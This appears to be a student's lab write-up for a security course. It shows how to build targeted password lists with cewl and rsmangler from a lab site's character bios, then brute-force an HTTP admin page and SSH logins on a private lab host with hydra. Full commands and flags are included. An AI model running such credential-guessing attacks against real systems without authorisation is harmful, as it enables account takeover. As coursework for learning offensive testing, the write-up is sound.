## CEWL
> The Custom Wordlist Generator([cewl](https://www.kali.org/tools/cewl/)) included in Kali, crawls websites and creates a custom wordlist.

Using cewl, I created a custom wordlist based off each character's bio from the page https://10.0.5.21/bios/characters_name. And this would be outputted to the wordlist file based off the Capital letters of the character's bios.

The full command is:
```
sudo cewl -d 1 https://10.0.5.21/bios/{character} | egrep '^[A-Z]' >> {character}_long.txt
```
Output:

![image](https://github.com/seabar24/SEC-335/assets/71162295/584a6a24-a32c-42e6-bf87-0865449db577)

- `d`: Used for the depth of the cewl search. (In this case only 1 depth or the page itself)
- `egrep`: Used to filter only the words with capital letters in them on the page 

## rsmangler
> [rsmangler](https://www.kali.org/tools/rsmangler/) is a tool that takes wordlists and "mangles" them by adding, leet speak, numbers, years, mix case, special characters and various other flags.

The command used made the short list of words a lot longer to provide possible passwords that could be used for password guessing.

The command is:
```
rsmangler --file {character}_short.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output {character}_mangled.txt
```
- `x`: Sets the maximum word length
- `m`: Sets the minimum word length
- `l`: Lowercase words
- `s`: Swaps the case of the words
- `e`: Add "ed" to the end of words
- `i`: Add "ing" to the end of words
- `p`: Changes the order of the words
- `u`: Uppercase words
- `a`: Creates an acronym of the words entered and adds it to the wordlist
- `output`: The output file for the mangled text 

Output:

![image](https://github.com/seabar24/SEC-335/assets/71162295/d9eba892-7aa5-4536-8559-946e86cd8468)


## hydra
> [Hydra](https://www.kali.org/tools/hydra/) is a parallelized login cracker which supports numerous protocols to attack.

During the reconnaissance phase for the site, there was an admin page found. Using this knowledge, our wordlist, and hydra we can password guess the admin credentials to login.

The command to do so for normal password guessing is:
```
sudo hydra -l {character} -P {character}_mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"
```
- `l`: Login/Username 
- `P`: Tries password or tries path to file with passwords
- `s`: Port if it's default
- `f`: Exits when a password has been found

This takes awhile per character whose password is trying to be guessed. About 20-30 mins, and if problems arise or no passwords are found, try re-mangling and rearranging the word guesses.

Output:

![image](https://github.com/seabar24/SEC-335/assets/71162295/42337c32-5457-44a1-b131-11b21c2d98c0)

### SSH Login

Similarly, you can use hydra with ssh login as well. The command is:

```
hydra -l {charactersf+lname} -P {character}_mangled.txt 10.0.5.21 -t 4 ssh
```
- `t`: run TASKS number of connects in parallel per target

Output:

![image](https://github.com/seabar24/SEC-335/assets/71162295/0b3e56f1-3a2e-4ec6-a239-3386a88c0169)
